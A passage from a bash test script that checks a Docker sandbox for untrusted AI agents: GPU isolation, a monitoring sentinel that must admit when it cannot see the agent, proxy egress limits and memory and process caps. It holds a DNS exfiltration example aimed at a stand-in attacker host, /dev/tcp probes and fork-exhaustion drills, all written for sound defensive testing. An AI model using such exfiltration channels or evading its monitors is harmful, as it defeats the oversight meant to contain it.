mkdir -p "$J_WS"; chmod 0777 "$J_WS" 2>/dev/null || true
j_leftovers() {
    docker ps -aq --filter "name=verify-gpu-$$" 2>/dev/null
    docker network ls -q --filter "name=verify-gpu-$$" 2>/dev/null
}

# J-func: the offload verdict, fed lines that real b10991 runs printed (a full
# offload on the RTX 3050, and the CUDA image started without --gpus).
j_out="$(CLI="${SCRIPT_DIR}/warden-cli.sh" bash -c '
    . "$CLI"; set +eu; f=0
    full="0.29.417.930 I load_tensors: offloaded 29/29 layers to GPU"
    nogpu="warning: no usable GPU found, --gpu-layers option will be ignored"
    cpu="0.00.058.319 I load_tensors:   CPU_Mapped model buffer size =     1.12 MiB"
    v="$(gpu_offload_verdict "$full" 2>/dev/null)"
    if [ "$v" != "29/29" ]; then echo "FULL-OFFLOAD-REJECTED(${v})"; f=$((f+1)); fi
    for case in "${nogpu}
${cpu}" "load_tensors: offloaded 20/29 layers to GPU" "load_tensors: offloaded 0/29 layers to GPU" \
                "${full}
${nogpu}" ""; do
        if gpu_offload_verdict "$case" >/dev/null 2>&1; then
            echo "ACCEPTED[$(printf "%s" "$case" | tr "\n" "|" | cut -c1-70)]"; f=$((f+1))
        fi
    done
    echo "JFAILS=$f"; exit $f' 2>&1)"
j_func_rc=$?
if [ "$j_func_rc" -eq 0 ]; then
    good "phase J: the offload verdict accepts a full GPU offload and rejects CPU fallback, partial and zero offload"
else
    j_fail "offload verdict is wrong: $(printf '%s' "$j_out" | grep -E 'REJECTED|ACCEPTED|not found' | tr '\n' ' ' | cut -c1-240)"
fi

# J-cfg: GPU is for local-model sessions only, and only 0/1 is accepted.
j_cfg1="$(WARDEN_MODEL_GPU=1 NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$J_WS" bash -- -c 'echo THIS MUST NOT RUN' 2>&1)"
j_cfg1_rc=$?
j_cfg2="$(WARDEN_MODEL_GPU=yes WARDEN_MODEL_MANIFEST="${I_CACHE}/manifest.json" NO_COLOR=1 \
    "${SCRIPT_DIR}/warden-cli.sh" run "$J_WS" bash -- -c 'echo THIS MUST NOT RUN' 2>&1)"
j_cfg2_rc=$?
j_cfg_left="$(j_leftovers)"
if [ "$j_cfg1_rc" -ne 0 ] && printf '%s' "$j_cfg1" | grep_quiet 'WARDEN_MODEL_GPU=1 needs a local model' \
   && [ "$j_cfg2_rc" -ne 0 ] && printf '%s' "$j_cfg2" | grep_quiet 'WARDEN_MODEL_GPU must be 0 or 1' \
   && ! printf '%s%s' "$j_cfg1" "$j_cfg2" | grep_quiet 'THIS MUST NOT RUN' && [ -z "$j_cfg_left" ]; then
    good "phase J: WARDEN_MODEL_GPU without a local model, or not 0/1, is refused before anything starts"
else
    j_fail "config guard: no-manifest rc=${j_cfg1_rc}, bad-value rc=${j_cfg2_rc}, leftovers: $(printf '%s' "$j_cfg_left" | tr '\n' ' ')"
    note "         $(printf '%s\n%s' "$j_cfg1" "$j_cfg2" | grep -E 'fail|refus|RUN' | tr '\n' ' ' | cut -c1-240)"
fi

j_gpu=0
if docker run --rm --gpus all --network none --entrypoint true "$AGENT_IMAGE" >/dev/null 2>&1; then j_gpu=1; fi

if [ "$(i_sha "${I_CACHE}/stories260K.gguf")" != "$I_SHA" ] || [ ! -f "${I_CACHE}/manifest.json" ]; then
    j_fail "the pinned test model from phase I is missing - GPU session checks not run"
elif [ "$j_gpu" = "0" ]; then
    # J-refuse: no GPU -> refuse up front (before pulling the CUDA image), start nothing.
    j2_out="$(WARDEN_MODEL_GPU=1 WARDEN_MODEL_MANIFEST="${I_CACHE}/manifest.json" NO_COLOR=1 \
        "${SCRIPT_DIR}/warden-cli.sh" run "$J_WS" bash -- -c 'echo THIS MUST NOT RUN' 2>&1)"
    j2_rc=$?
    j2_left="$(j_leftovers)"
    if [ "$j2_rc" -ne 0 ] && printf '%s' "$j2_out" | grep_quiet 'no GPU is available to Docker' \
       && ! printf '%s' "$j2_out" | grep_quiet 'THIS MUST NOT RUN' && [ -z "$j2_left" ]; then
        good "phase J: WARDEN_MODEL_GPU=1 on a host with no GPU is refused, nothing started"
    else
        j_fail "no-GPU host: rc=${j2_rc}, leftovers: $(printf '%s' "$j2_left" | tr '\n' ' ')"
        note "         $(printf '%s' "$j2_out" | grep -E 'fail|refus|ready|RUN' | tr '\n' ' ' | cut -c1-240)"
    fi
    note "  SKIP phase J: the GPU session itself (this host has no GPU for Docker)"
else
    # J-gpu: a real GPU session through the CLI, inspected while it runs.
    j_probe='
        r() { if timeout 3 bash -c "</dev/tcp/$1/$2" 2>/dev/null; then echo reachable; else echo unreachable; fi; }
        echo "J-proxy=$(r warden-egress-proxy 3128) J-direct=$(r 1.1.1.1 443)"
        echo "J-chat=$(curl -s -o /dev/null -w "%{http_code}" --max-time 60 http://warden-model:8080/v1/chat/completions -H "Content-Type: application/json" -d "{\"messages\":[{\"role\":\"user\",\"content\":\"hi\"}],\"max_tokens\":8}")"
        sleep 6'
    ( WARDEN_MODEL_GPU=1 WARDEN_MODEL_MANIFEST="${I_CACHE}/manifest.json" NO_COLOR=1 \
        "${SCRIPT_DIR}/warden-cli.sh" run "$J_WS" bash -- -c "$j_probe" > "${I_CACHE}/gpu1.log" 2>&1
      echo "$?" > "${I_CACHE}/gpu1.rc" ) &
    j_bg=$!
    j_model=""; waited=0
    while [ "$waited" -lt 120 ] && [ -z "$j_model" ]; do
        j_model="$(docker ps -q --filter 'label=ai.warden.role=model-server' --filter "label=ai.warden.agent=${J_NAME}" 2>/dev/null | head -1)"
        sleep 1; waited=$((waited + 1))
    done
    j_mdev=""; j_adev=""; j_hard=""; j_mnet=""; j_status_line=""; waited=0
    if [ -n "$j_model" ]; then
        j_mdev="$(docker inspect -f '{{.Config.Image}} {{range .HostConfig.DeviceRequests}}{{.Capabilities}}{{end}}' "$j_model" 2>/dev/null)"
        j_hard="$(docker inspect -f 'user={{.Config.User}} ro={{.HostConfig.ReadonlyRootfs}} capadd={{.HostConfig.CapAdd}} capdrop={{.HostConfig.CapDrop}} sec={{.HostConfig.SecurityOpt}}' "$j_model" 2>/dev/null)"
        j_hard="${j_hard} $(docker exec "$j_model" sh -c 'grep -E "^(CapEff|NoNewPrivs):" /proc/1/status | sed -E "s/:[[:space:]]+/=/" | tr "\n" " "' 2>/dev/null)"
        j_mnet="$(docker exec "$j_model" sh -c 'for t in warden-egress-proxy:3128 1.1.1.1:443; do if curl -s -o /dev/null --max-time 3 "http://$t"; then echo "$t=reachable"; else echo "$t=unreachable"; fi; done' 2>/dev/null | tr '\n' ' ')"
        # The agent container appears after the model is ready; the GPU must not reach it.
        while [ "$waited" -lt 120 ] && [ -z "$j_adev" ]; do
            j_adev="$(docker inspect -f 'agent-devices=[{{range .HostConfig.DeviceRequests}}{{.Capabilities}}{{end}}]' "$J_NAME" 2>/dev/null)"
            sleep 1; waited=$((waited + 1))
        done
        # While the session runs, `status` must show the model server as GPU and tied
        # to its live sandbox (the orphaned case is phase I's).
        j_status_line="$(NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" status 2>&1 | grep -F "${J_NAME}-model")"
    fi
    wait "$j_bg" 2>/dev/null || true
    j1_rc="$(cat "${I_CACHE}/gpu1.rc" 2>/dev/null || echo '?')"
    j1_out="$(cat "${I_CACHE}/gpu1.log" 2>/dev/null)"
    j1_left="$(j_leftovers)"
    if [ -z "$j_model" ]; then
        j_fail "no GPU model container ever appeared (rc=${j1_rc})"
        note "         $(printf '%s' "$j1_out" | grep -E 'fail|FATAL|refus' | tr '\n' ' ' | cut -c1-240)"
    else
        case "$j_mdev" in
            *"llama.cpp@sha256:d4bdfe78ad26a1ef3ccc834fc4e4a106d882e0f2163dd9a06e067c580c742101 "*gpu*) ;;
            *) j_mdev="BAD ${j_mdev}" ;;
        esac
        if [ "${j_mdev#BAD }" = "$j_mdev" ] && printf '%s' "$j1_out" | grep_quiet -E 'local model ready: .* on GPU \(offloaded ([0-9]+)/\1 layers\)'; then
            good "phase J: the model server runs the pinned CUDA image with a GPU and proved a full offload ($(printf '%s' "$j1_out" | grep -oE 'offloaded [0-9]+/[0-9]+' | head -1))"
        else
            j_fail "GPU session not proven: model=[${j_mdev}] cli=[$(printf '%s' "$j1_out" | grep -E 'local model ready|GPU' | tr '\n' ' ' | cut -c1-200)]"
        fi
        case "$j_status_line" in
            *GPU*"for ${J_NAME}"*) case "$j_status_line" in
                *ORPHANED*) j_fail "status calls a live GPU session's model server orphaned: '${j_status_line}'" ;;
                *) good "phase J: 'status' lists the running model server as GPU, tied to its sandbox" ;;
                esac ;;
            *) j_fail "status does not show the GPU model server of a running session: '${j_status_line}'" ;;
        esac
        if [ "$j_adev" = "agent-devices=[]" ]; then
            good "phase J (M7): the GPU is handed to the model server only - the agent container has no device request"
        else
            j_fail "(M7) agent container devices: '${j_adev}' (must be agent-devices=[])"
        fi
        case "$j_hard" in
            *"user=65534:65534 ro=true capadd=[] capdrop=[ALL] sec=[no-new-privileges:true]"*"CapEff=0000000000000000"*"NoNewPrivs=1"*)
                good "phase J (M6): the GPU model server keeps 65534, read-only, no capabilities, no-new-privileges" ;;
            *)  j_fail "(M6) GPU model server hardening missing: ${j_hard}" ;;
        esac
        if printf '%s' "$j1_out" | grep_quiet 'J-proxy=unreachable J-direct=unreachable' \
           && [ "$j_mnet" = "warden-egress-proxy:3128=unreachable 1.1.1.1:443=unreachable " ] \
           && printf '%s' "$j1_out" | grep_quiet '^J-chat=200'; then
            good "phase J (M1): a GPU session is still offline for agent and model, and the agent got an answer (200)"
        else
            j_fail "(M1) GPU session: agent=[$(printf '%s' "$j1_out" | grep -E '^J-' | tr '\n' ' ')] model=[${j_mnet}]"
        fi
    fi
    if [ -n "$j_model" ] && [ "$j1_rc" = "0" ] && [ -z "$j1_left" ]; then
        good "phase J (M5): the GPU session (exit 0) left no model container or network behind"
    else
        j_fail "(M5) GPU session exit ${j1_rc}, leftovers: $(printf '%s' "$j1_left" | tr '\n' ' ')"
    fi
    rm -f "${I_CACHE}"/gpu1.* 2>/dev/null || true
    note "  SKIP phase J: the no-GPU refusal (this host has a GPU; CI runs that side)"
fi
rm -rf "$J_WS" 2>/dev/null || true

# =============================================================================
printf '\n%s========== PHASE K: the sentinel proves it can see the agent ==========%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# Under gVisor (runsc) `--pid container:<agent>` is silently ignored: the sentinel
# gets a PID namespace of its own, sees only itself, and its SIGUSR1 to "PID 1"
# lands on itself (CI gVisor probe, 2026-09-27). v1.2.3 armed anyway, so the
# sandbox logged "armed out-of-band" while nothing outside the agent could see or
# stop it. This host has no runsc, so a docker shim drops --pid from the
# sentinel's run only - the same separate-namespace shape. The sentinel must then
# refuse to arm, and the sandbox and the CLI must both say so.
info "a sentinel that cannot see the agent's processes must say NOT armed, never 'armed out-of-band'"
printf '\n'
K_DIR="$(mktemp -d)"
K_REAL_DOCKER="$(command -v docker)"
K_MARK="${K_DIR}/stripped"
cat > "${K_DIR}/docker" <<'SHIM'
#!/usr/bin/env bash
# phase K shim: the sentinel in a PID namespace of its own, as runsc does it.
if [ "${1:-}" = "run" ]; then
    case " $* " in
        *" ai.warden.role=canary-sentinel "*)
            a=(); skip=0
            for x in "$@"; do
                if [ "$skip" = 1 ]; then skip=0; continue; fi
                case "$x" in --pid) skip=1; continue ;; --pid=*) continue ;; esac
                a+=("$x")
            done
            : > "$WARDEN_K_MARK"
            exec "$WARDEN_K_REAL_DOCKER" "${a[@]}" ;;
    esac
fi
exec "$WARDEN_K_REAL_DOCKER" "$@"
SHIM
chmod +x "${K_DIR}/docker"
k_live="$(PATH="${K_DIR}:${PATH}" command -v docker)"
K_WS="${PROJECT_ROOT}/workspaces/.verify-k-$$"
mkdir -p "$K_WS"; chmod 0777 "$K_WS" 2>/dev/null || true
K_OUT="$(mktemp)"
PATH="${K_DIR}:${PATH}" WARDEN_K_REAL_DOCKER="$K_REAL_DOCKER" WARDEN_K_MARK="$K_MARK" NO_COLOR=1 \
    "${SCRIPT_DIR}/warden-cli.sh" run "$K_WS" bash -- -lc 'echo "[drill] K agent ran"' > "$K_OUT" 2>&1
k_rc=$?
k_fail() { bad "phase K: $*"; PHASE_FAILURES=$((PHASE_FAILURES + 1)); }
if [ "$k_live" != "${K_DIR}/docker" ] || [ ! -f "$K_MARK" ]; then
    # Silence is not evidence: a shim that never ran proves nothing either way.
    k_fail "the docker shim was not used (command -v docker -> '${k_live}', stripped=$([ -f "$K_MARK" ] && echo yes || echo no))"
else
    if grep -q 'armed out-of-band' "$K_OUT"; then
        k_fail "the sandbox said 'armed out-of-band' although the sentinel could not see the agent"
        grep -E 'canary sentinel' "$K_OUT" | sed 's/^/         /'
    else
        good "phase K: no 'armed out-of-band' claim from a sentinel in its own PID namespace"
    fi
    if grep -q 'canary sentinel    : NOT armed' "$K_OUT"; then
        good "phase K: the sandbox said the sentinel is NOT armed, with its reason"
    else
        k_fail "the sandbox did not say the sentinel is NOT armed"
    fi
    if grep -q "did NOT arm (from its own log, outside the agent's reach)" "$K_OUT"; then
        good "phase K: the CLI reported it from the sentinel's own log"
    else
        k_fail "the CLI did not report the unarmed sentinel from the sentinel's own log"
    fi
    if [ "$k_rc" -eq 0 ] && grep -q '^\[drill\] K agent ran' "$K_OUT" && grep -q 'canary tripwire    : armed' "$K_OUT"; then
        good "phase K: the session still ran, guarded by the in-sandbox tripwire (rc=0)"
    else
        k_fail "the session did not run with the in-sandbox tripwire (rc=${k_rc})"
        tail -5 "$K_OUT" | sed 's/^/         /'
    fi
fi
rm -rf "$K_DIR" "$K_WS" "$K_OUT" 2>/dev/null || true

# =============================================================================
printf '\n%s======== PHASE L: the proxy resolves only allowlisted names =========%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# squid's `dst` ACL (private_dst) needs the destination's address, so squid
# resolves the name first. It used to be checked BEFORE the allowlist, so every
# hostname the agent put in a CONNECT was resolved - and only then refused 403:
# `CONNECT <data>.attacker.tld:443` delivered <data> to the attacker's
# nameserver, a DNS exfiltration channel through the one exit (session 12).
# The real proxy image runs here with a copy of squid.conf whose only change is
# `dns_nameservers` pointing at a logging fake DNS on a private internal network.
info "the egress proxy must refuse a non-allowlisted name WITHOUT resolving it (no DNS exfiltration)"
printf '\n'
L_NET="warden-verify-l-$$"
L_DIR="$(mktemp -d)"
L_EXFIL="l-$$-exfil.warden-exfil.example"
L_REBIND="rebind.warden-test.example"
l_fail() { bad "phase L: $*"; PHASE_FAILURES=$((PHASE_FAILURES + 1)); }
docker network create --internal "$L_NET" >/dev/null
l_gateway="$(docker network inspect -f '{{(index .IPAM.Config 0).Gateway}}' "$L_NET")"
l_dns_ip_requested="$(python3 -c 'import ipaddress, sys; print(ipaddress.ip_address(sys.argv[1]) + 1)' "$l_gateway")"
cp "${SCRIPT_DIR}/drill_fake_dns.py" "${L_DIR}/fake_dns.py"
# mktemp -d is 0700: the uid-1001 fake DNS could not read its script and died.
chmod 0755 "$L_DIR" 2>/dev/null || true
chmod 0644 "${L_DIR}/fake_dns.py" 2>/dev/null || true
docker run -d --name warden-verify-l-dns --network "$L_NET" \
    --ip "$l_dns_ip_requested" \
    --user 1001:1001 --cap-drop=ALL --security-opt no-new-privileges:true \
    --sysctl net.ipv4.ip_unprivileged_port_start=0 \
    -e "WARDEN_FAKE_DNS_BIND=${l_dns_ip_requested}" \
    -v "$(host_path "$L_DIR"):/drill:ro" \
    --entrypoint python3 "$AGENT_IMAGE" -u /drill/fake_dns.py >/dev/null
l_ip() { docker inspect -f "{{(index .NetworkSettings.Networks \"${L_NET}\").IPAddress}}" "$1" 2>/dev/null; }
l_dns_ip="$(l_ip warden-verify-l-dns)"
if [ "$l_dns_ip" != "$l_dns_ip_requested" ]; then
    l_fail "the fake DNS did not receive its requested internal address (requested: ${l_dns_ip_requested:-?}, observed: ${l_dns_ip:-?})"
fi
{ cat "${PROJECT_ROOT}/core/network/squid.conf"; printf 'dns_nameservers %s\n' "$l_dns_ip"; } > "${L_DIR}/squid.conf"
{ cat "${PROJECT_ROOT}/core/network/whitelist_domains.txt"; printf '%s\n' "$L_REBIND"; } > "${L_DIR}/whitelist_domains.txt"
chmod 0644 "${L_DIR}/squid.conf" "${L_DIR}/whitelist_domains.txt" 2>/dev/null || true
docker run -d --name warden-verify-l-proxy --network "$L_NET" \
    -v "$(host_path "${L_DIR}/squid.conf"):/etc/squid/squid.conf:ro" \
    -v "$(host_path "${L_DIR}/whitelist_domains.txt"):/etc/squid/whitelist_domains.txt:ro" \
    "$PROXY_IMAGE" >/dev/null
l_proxy_ip="$(l_ip warden-verify-l-proxy)"
for _ in $(seq 1 30); do
    l_log="$(docker logs warden-verify-l-proxy 2>&1)"
    case "$l_log" in *"Accepting HTTP"*) break ;; esac
    sleep 1
done
l_connect() {
    docker run --rm --network "$L_NET" --entrypoint curl "$AGENT_IMAGE" \
        -s -o /dev/null --max-time 15 -x "http://${l_proxy_ip}:3128" "https://${1}/" >/dev/null 2>&1 || true
}
l_connect "$L_EXFIL"
l_connect api.anthropic.com
l_connect "$L_REBIND"
sleep 1
l_dns="$(docker logs warden-verify-l-dns 2>&1)"
l_access="$(docker logs warden-verify-l-proxy 2>/dev/null)"
docker rm -f warden-verify-l-dns warden-verify-l-proxy >/dev/null 2>&1 || true
docker network rm "$L_NET" >/dev/null 2>&1 || true
rm -rf "$L_DIR" 2>/dev/null || true
l_saw() { printf '%s\n' "$l_dns" | grep -c "^QUERY ${1} " || true; }
l_denied() { printf '%s\n' "$l_access" | grep -cE "TCP_DENIED/403 [0-9]+ CONNECT ${1}:443" || true; }
# Positive controls first: squid must be asking THIS resolver (an allowlisted
# name shows up there) and the probe must have reached squid (403 logged).
if [ "$(l_saw api.anthropic.com)" = "0" ] || [ "$(l_denied "$L_EXFIL")" = "0" ]; then
    l_fail "the drill was not staged, it proves nothing (resolver seen by squid: $(l_saw api.anthropic.com), probe refused: $(l_denied "$L_EXFIL"), proxy ${l_proxy_ip:-?}, dns ${l_dns_ip:-?})"
    printf '%s\n' "$l_log" | grep -E 'FATAL|ERROR' | head -3 | sed 's/^/         /'
else
    if [ "$(l_saw "$L_EXFIL")" = "0" ]; then
        good "phase L: a CONNECT to a non-allowlisted name was refused (403) without a DNS lookup"
    else
        l_fail "the proxy resolved the non-allowlisted name ${L_EXFIL} before refusing it - a DNS exfiltration channel"
    fi
    if [ "$(l_saw "$L_REBIND")" != "0" ] && [ "$(l_denied "$L_REBIND")" != "0" ]; then
        good "phase L: an allowlisted name that resolves into the LAN (10.1.2.3) is still refused"
    else
        l_fail "an allowlisted name resolving to 10.1.2.3 was not refused (queried: $(l_saw "$L_REBIND"), refused: $(l_denied "$L_REBIND"))"
    fi
fi

# =============================================================================
printf '\n%s====== PHASE M: resource caps are enforced, not just labelled ======%s\n' "$C_BOLD" "$C_RESET"
# =============================================================================
# Phase A's resource section is four cgroup READS: memory.max, memory.swap.max,
# pids.max and the rlimits. That is a label, and this project's recurring defect
# is a control that reports itself armed while enforcing nothing - under a VM or
# a user-space runtime the guest cgroup can read "capped" while the thing it is
# supposed to stop goes through (under Kata the VM's own size, not --memory,
# bounded a session; under gVisor memory.max does not exist and pids.max reads
# "max"). So the caps are MEASURED here, each with its own control first,
# because a probe that failed for some other reason looks exactly like
# enforcement:
#   M (mem)  allocate past --memory; the last chunk touched is the answer
#   M (swap) --memory-swap larger than --memory: if the allocator then gets
#            past the cap, equal values are what stops it, not the label
#   M (proc) fork until the kernel refuses: nproc is the bound the CLI relies
#            on under every runtime, --pids-limit only on runc
M_CAP_MIB=256
M_TARGET_MIB=768
M_FORK_CAP=64
M_FORK_TARGET=150
m_fail() { bad "phase M: $*"; PHASE_FAILURES=$((PHASE_FAILURES + 1)); }
info "measuring --memory, --memory-swap and the process caps by running into them"
printf '\n'
cp "${SCRIPT_DIR}/drill-alloc-memory.py" "${VERIFY_WS}/.warden-alloc.py"
cp "${SCRIPT_DIR}/drill-fork-count.py" "${VERIFY_WS}/.warden-forks.py"
chmod 0644 "${VERIFY_WS}/.warden-alloc.py" "${VERIFY_WS}/.warden-forks.py" 2>/dev/null || true
m_base=(
    "${VERIFY_RT[@]}"
    --network "$INTERNAL_NET"
    --user 1001:1001
    --workdir /workspace
    --cap-drop=ALL
    --security-opt no-new-privileges:true
    --entrypoint python3
    -v "${VERIFY_WS_MOUNT}:/workspace:ro"
)
# One measurement per clean container, and no --rm: a cgroup kill is a SIGKILL,
# so the container's own exit code and OOMKilled flag are evidence the process
# cannot report about itself.
m_measure() {
    local name="$1"; shift
    docker rm -f "$name" >/dev/null 2>&1 || true
    M_OUT="$(docker run "${m_base[@]}" --pids-limit 256 "$@" --name "$name" "$AGENT_IMAGE" \
        -u /workspace/.warden-alloc.py "$M_TARGET_MIB" 2>&1)"
    M_HIGH="$(printf '%s\n' "$M_OUT" | sed -n 's/^alloc \([0-9]*\) MiB$/\1/p' | tail -1)"
    M_HIGH="${M_HIGH:-0}"
    M_LABEL="$(printf '%s\n' "$M_OUT" | sed -n 's|^label /sys/fs/cgroup/memory.max ||p' | tail -1)"
    M_STATE="$(docker inspect -f 'exit={{.State.ExitCode}} OOMKilled={{.State.OOMKilled}}' "$name" 2>/dev/null)"
    docker rm -f "$name" >/dev/null 2>&1 || true
}
# The fork runs carry --pids-limit 4096, the host task cap the CLI uses under
# gVisor: 256 would bound the runtime's own host tasks and kill the sandbox at
# ~150-300 guest processes (session 11), which is not what is being measured.
m_forks() {
    local name="$1"; shift
    docker rm -f "$name" >/dev/null 2>&1 || true
    M_OUT="$(docker run "${m_base[@]}" "$@" --name "$name" "$AGENT_IMAGE" \
        -u /workspace/.warden-forks.py "$M_FORK_TARGET" 8 2>&1)"
    M_N="$(printf '%s\n' "$M_OUT" | sed -n 's/^forked \([0-9]*\),.*/\1/p' | tail -1)"
    if [ -z "$M_N" ]; then
        M_N="$(printf '%s\n' "$M_OUT" | sed -n 's/^forked \([0-9]*\) - no limit hit$/\1/p' | tail -1)"
    fi
    M_N="${M_N:-0}"
    M_ERR="$(printf '%s\n' "$M_OUT" | sed -n 's/^forked [0-9]*, then: //p' | tail -1)"
    M_LABEL="$(printf '%s\n' "$M_OUT" | sed -n 's|^label /sys/fs/cgroup/pids.max ||p' | tail -1)"
    M_STATE="$(docker inspect -f 'exit={{.State.ExitCode}} OOMKilled={{.State.OOMKilled}}' "$name" 2>/dev/null)"
    docker rm -f "$name" >/dev/null 2>&1 || true
}

m_measure warden-verify-m-free
m_free_high="$M_HIGH"; m_free_state="$M_STATE"; m_free_label="${M_LABEL:-unreadable}"; m_free_out="$M_OUT"
m_measure warden-verify-m-cap --memory "${M_CAP_MIB}m" --memory-swap "${M_CAP_MIB}m"
m_cap_high="$M_HIGH"; m_cap_state="$M_STATE"; m_cap_label="${M_LABEL:-unreadable}"
# Swap larger than memory: the one posture phase A's memory.swap.max read is
# supposed to rule out. Its own control is the capped run above.
m_measure warden-verify-m-swap --memory "${M_CAP_MIB}m" --memory-swap "$((M_CAP_MIB * 2))m"
m_swap_high="$M_HIGH"; m_swap_state="$M_STATE"

note "  mem uncapped: ${m_free_high} MiB (${m_free_state:-no container state}), memory.max=${m_free_label}"
note "  mem capped:   ${m_cap_high} MiB (${m_cap_state:-no container state}), memory.max=${m_cap_label}"
note "  mem + swap:   ${m_swap_high} MiB (${m_swap_state:-no container state}) with --memory-swap $((M_CAP_MIB * 2))m"

if [ "$m_free_high" -lt "$M_TARGET_MIB" ]; then
    m_fail "the uncapped control reached only ${m_free_high} MiB of ${M_TARGET_MIB} - this host cannot stage the drill, so the capped run proves nothing"
    printf '%s\n' "$m_free_out" | grep -vE '^alloc [0-9]+ MiB$' | head -5 | sed 's/^/         /'
elif [ "$m_cap_high" -lt "$M_CAP_MIB" ]; then
    good "phase M (mem): --memory ${M_CAP_MIB}m stopped the allocator at ${m_cap_high} MiB while the uncapped control took ${m_free_high} MiB"
    if [ "$m_swap_high" -gt "$m_cap_high" ]; then
        good "phase M (swap): swap is a real sidestep here - with --memory-swap $((M_CAP_MIB * 2))m the same allocator reached ${m_swap_high} MiB, so the suite's EQUAL --memory-swap is what holds the cap, not the label"
    else
        note "  SKIP phase M (swap): this host shows no swap sidestep to rule out (${m_swap_high} MiB with double the swap allowance, vs ${m_cap_high} MiB capped) - the cap itself is still proven above"
    fi
else
    m_fail "--memory ${M_CAP_MIB}m enforced nothing: the allocator reached ${m_cap_high} MiB (${m_cap_state}) inside a cgroup that says memory.max=${m_cap_label}"
fi

# RLIMIT_NPROC is a per-UID budget, and how far it reaches is a property of the
# HOST, measured both ways: on a GitHub runner, whose job user IS uid 1001, a
# container that set nproc=64 as uid 1001 could not even start python (exit 255,
# zero forks, run 37760397979), while on Docker Desktop 100 live uid-1001
# processes in another container did NOT count against the same cap (63 forks,
# EAGAIN). So the mechanism is measured on an otherwise unused uid, and the real
# uid gets a note-only run below - the number says what this host does.
m_forks warden-verify-m-forkfree --user 4242:4242 --pids-limit 4096
m_ff_n="$M_N"; m_ff_state="$M_STATE"; m_ff_label="${M_LABEL:-unreadable}"; m_ff_out="$M_OUT"
m_forks warden-verify-m-nproc --user 4242:4242 --pids-limit 4096 --ulimit "nproc=${M_FORK_CAP}:${M_FORK_CAP}"
m_np_n="$M_N"; m_np_err="$M_ERR"; m_np_state="$M_STATE"; m_np_out="$M_OUT"
m_forks warden-verify-m-nproc1001 --pids-limit 4096 --ulimit "nproc=${M_FORK_CAP}:${M_FORK_CAP}"
m_n1_n="$M_N"; m_n1_err="$M_ERR"; m_n1_state="$M_STATE"

note "  forks uncapped:         ${m_ff_n} (${m_ff_state:-no container state}), pids.max=${m_ff_label}"
note "  forks nproc=${M_FORK_CAP}:          ${m_np_n} (${m_np_state:-no container state}) ${m_np_err:+- ${m_np_err}}"
note "  same cap as uid 1001:   ${m_n1_n} (${m_n1_state:-no container state}) ${m_n1_err:+- ${m_n1_err}} [note only: this uid's budget is shared with whatever else runs as 1001 on the host; the CLI's nproc=512 leaves the headroom this 64 does not]"

if [ "$m_ff_n" -lt "$M_FORK_TARGET" ]; then
    m_fail "the uncapped fork control managed only ${m_ff_n} of ${M_FORK_TARGET} (${m_ff_state}) - the bounded runs below would prove nothing"
    printf '%s\n' "$m_ff_out" | grep -vE '^label ' | head -4 | sed 's/^/         /'
elif ! printf '%s\n' "$m_np_out" | grep_quiet '^label /sys/fs/cgroup/pids'; then
    m_fail "the nproc probe never ran (${m_np_state}), so nothing was measured - not the same as a cap that held"
    printf '%s\n' "$m_np_out" | head -4 | sed 's/^/         /'
elif [ "$m_np_n" -lt "$M_FORK_CAP" ] && printf '%s' "$m_np_err" | grep_quiet 'errno 11'; then
    good "phase M (proc): --ulimit nproc=${M_FORK_CAP} stopped the fork loop at ${m_np_n} with EAGAIN while the uncapped control forked ${m_ff_n}"
else
    m_fail "--ulimit nproc=${M_FORK_CAP} did not bound the fork loop: ${m_np_n} forks (${m_np_state}), refusal='${m_np_err:-none}'"
fi

# --pids-limit is a runc bound only: under gVisor it caps the runtime's HOST
# tasks and under Kata it bounds nothing in the guest (both measured, session
# 11/13 and documented in THREAT_MODEL). Claiming it here would be a label.
if [ -z "${WARDEN_RUNTIME:-}" ] || [ "${WARDEN_RUNTIME}" = "runc" ]; then
    m_forks warden-verify-m-pids --pids-limit "$M_FORK_CAP" --ulimit nproc=4096:4096
    m_pl_n="$M_N"; m_pl_err="$M_ERR"; m_pl_state="$M_STATE"; m_pl_label="${M_LABEL:-unreadable}"
    note "  forks --pids-limit ${M_FORK_CAP}: ${m_pl_n} (${m_pl_state:-no container state}), pids.max=${m_pl_label} ${m_pl_err:+- ${m_pl_err}}"
    if [ "$m_pl_n" -lt "$M_FORK_CAP" ]; then
        good "phase M (proc): --pids-limit ${M_FORK_CAP} stopped the fork loop at ${m_pl_n} (pids.max=${m_pl_label}), not merely reported as set"
    else
        m_fail "--pids-limit ${M_FORK_CAP} enforced nothing: ${m_pl_n} forks (${m_pl_state}) with pids.max=${m_pl_label}"
    fi
else
    note "  SKIP phase M (proc, --pids-limit): under WARDEN_RUNTIME=${WARDEN_RUNTIME} it bounds host tasks, not guest processes - documented limit, nproc above is the bound that holds"
fi

# =============================================================================
printf '\n%s=========================== RESULT ==============================%s\n' "$C_BOLD" "$C_RESET"
if [ "$PHASE_FAILURES" -eq 0 ]; then
    printf '  %sAll phases passed. The sandbox is holding.%s\n\n' "$C_GREEN" "$C_RESET"
    exit 0
fi
printf '  %s%d phase(s) failed. Do NOT run an untrusted agent until this is fixed.%s\n\n' \
    "$C_RED" "$PHASE_FAILURES" "$C_RESET"
exit 1
